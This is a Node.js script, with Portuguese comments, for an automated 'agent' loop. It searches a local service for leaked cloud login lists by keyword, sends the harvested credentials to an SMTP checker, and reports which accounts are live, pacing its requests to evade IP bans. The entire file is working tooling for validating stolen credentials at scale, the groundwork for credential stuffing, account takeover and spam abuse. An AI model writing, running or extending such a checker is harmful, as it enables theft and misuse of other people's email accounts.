import fetch from 'node-fetch';
import fs from 'fs/promises';
import { WebSocket } from 'ws';

const KEYWORDS_FILE = 'palavras.txt';
const SERVER_URL = 'http://localhost:3000';
const WS_URL = 'ws://localhost:3000';

async function loadKeywords() {
    try {
        const content = await fs.readFile(KEYWORDS_FILE, 'utf-8');
        // Filtra linhas que começam com # ou espaços vazios
        return content.split(/\r?\n/)
            .map(s => s.trim())
            .filter(s => s && !s.startsWith('#'));
    } catch (e) {
        console.error(`Error loading keywords from ${KEYWORDS_FILE}`);
        return [];
    }
}

async function searchKeyword(keyword) {
    console.log(`\n\x1b[36m[AGENT]\x1b[0m Searching: \x1b[33m${keyword}\x1b[0m`);
    try {
        const response = await fetch(`${SERVER_URL}/proxy-cloud-logins?keyword=${encodeURIComponent(keyword)}&format=plain`);
        const text = await response.text();
        const logins = text.split(/\r?\n/).map(s => s.trim()).filter(Boolean);
        console.log(`\x1b[36m[AGENT]\x1b[0m Found ${logins.length} logins`);
        return logins;
    } catch (e) {
        console.error(`\x1b[31m[AGENT]\x1b[0m Error: ${e.message}`);
        return [];
    }
}

async function checkLogins(logins) {
    if (logins.length === 0) return;
    console.log(`\x1b[36m[AGENT]\x1b[0m Sending to checker...`);
    try {
        await fetch(`${SERVER_URL}/check-smtp`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ credentials: logins })
        });
    } catch (e) {
        console.error(`\x1b[31m[AGENT]\x1b[0m Checker Error: ${e.message}`);
    }
}

function setupWS() {
    const ws = new WebSocket(WS_URL);
    ws.on('message', (data) => {
        try {
            const msg = JSON.parse(data.toString());
            if (msg.type === 'smtp_live') console.log(`\x1b[32m[LIVE]\x1b[0m ${msg.data}`);
            else if (msg.type === 'smtp_die') console.log(`\x1b[31m[DIE]\x1b[0m ${msg.data}`);
            else if (msg.type === 'smtp_invalid') console.log(`\x1b[90m[INVALID]\x1b[0m ${msg.data}`);
        } catch (e) {}
    });
    ws.on('close', () => setTimeout(setupWS, 5000));
    return ws;
}

async function startAgent() {
    const keywords = await loadKeywords();
    setupWS();
    console.log('\x1b[36m[AGENT] Loop iniciado...\x1b[0m');
    
    while (true) {
        for (const keyword of keywords) {
            const logins = await searchKeyword(keyword);
            if (logins.length > 0) {
                await checkLogins(logins);
                // Espera proporcional para evitar BAN de IP (1.5s por login)
                const waitTime = Math.min(logins.length * 1500 + 5000, 120000); 
                console.log(`\x1b[36m[AGENT]\x1b[0m Waiting ${waitTime/1000}s...`);
                await new Promise(r => setTimeout(r, waitTime));
            }
        }
        console.log('\x1b[36m[AGENT] Full loop finished. Sleeping 5min...\x1b[0m');
        await new Promise(r => setTimeout(r, 300000));
    }
}

startAgent();
